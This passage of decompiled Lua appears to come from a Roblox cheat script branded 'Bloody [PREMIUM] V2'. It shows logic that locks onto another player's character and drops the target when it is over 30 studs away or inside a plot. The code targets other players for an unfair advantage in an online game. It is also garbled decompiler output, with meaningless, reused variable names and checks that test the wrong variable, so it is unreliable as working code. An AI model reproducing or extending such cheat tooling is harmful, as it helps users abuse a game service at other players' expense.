                                    d = activeForm.char;
                                    
                                    v1 = d.FindFirstChild(d, "Head");
                                    
                                    if e then
                                        
                                        g = d.FindFirstChild(d, u[v9]);
                                    end;
                                    
                                    if e then
                                        
                                        u = e.FindFirstChild(e, "HumanoidRootPart");
                                        
                                        if u then
                                            if (u.Position - v1.Position).Magnitude > 30 then
                                                d = r34;
                                                
                                                d.Notify(d, {
                                                    ["Title"] = "ERROR",
                                                    ["Image"] = "x",
                                                    ["Content"] = "Target exceeded 30 studs - Drop",
                                                    ["Duration"] = 3
                                                });
                                                
                                                StopCurrentForm();
                                                
                                                return;
                                            end;
                                        end;
                                    end;
                                end;
                                
                                if activeForm and activeForm.char then
                                    d = r222;
                                    
                                    e = d.GetPlayerFromCharacter(d, activeForm.char);
                                    
                                    if e then
                                        v1 = workspace;
                                        v1 = v1.FindFirstChild(v1, "Players") and v1.FindFirstChild(v1, e.Name);
                                        
                                        if v1 then
                                            
                                            u = v1.FindFirstChild(v1, "InPlot");
                                            
                                            if u then
                                                g = u.Value == true;
                                            end;
                                            
                                            if u then
                                                d = r34;
                                                
                                                d.Notify(d, {
                                                    ["Title"] = "ERROR",
                                                    ["Image"] = "x",
                                                    ["Content"] = "Target in plot - Drop",
                                                    ["Duration"] = 3
                                                });
                                                
                                                StopCurrentForm();
                                                
                                                return;
                                            end;
                                        end;
                                        
                                        u = e.FindFirstChild(e, "InPlot");
                                        
                                        if u then
                                            g = u.Value == true;
                                        end;
                                        
                                        if u then
                                            d = r34;
                                            
                                            d.Notify(d, {
                                                ["Title"] = "ERROR",
                                                ["Image"] = "x",
                                                ["Content"] = "Target in plot - Drop",
                                                ["Duration"] = 3
                                            });
                                            
                                            StopCurrentForm();
                                            
                                            return;
                                        end;
                                    end;
                                end;
                                
                                return; 
                            end);
                        end; 
                    end;
                    
                    return; 
                end)();
                
                vm323 = player.CharacterAdded;
                
                vm323.Connect(vm323, function(...)
                    if activeForm and activeForm.connection then
                        d = activeForm.connection;
                        
                        d.Disconnect(d);
                    end;
                    
                    activeForm = nil;
                    
                    return; 
                end);
                
                notify("Bloody [PREMIUM]", "V2");
                
                return;
            else
                
                vm82 = Color3.fromRGB(255, 0, 0);
            end;
        else
            
            vm82 = Color3.fromRGB(255, 0, 0);
        end;
    else
        oK = r26.CharacterAdded;
        
        dK = oK.Wait(oK);
    end;
end;

local v16 = d;
local v17 = v11[r26.Name];
local v18 = v17;

if v17 then
    return;
else
    v18 = v13[r26.Name];
end;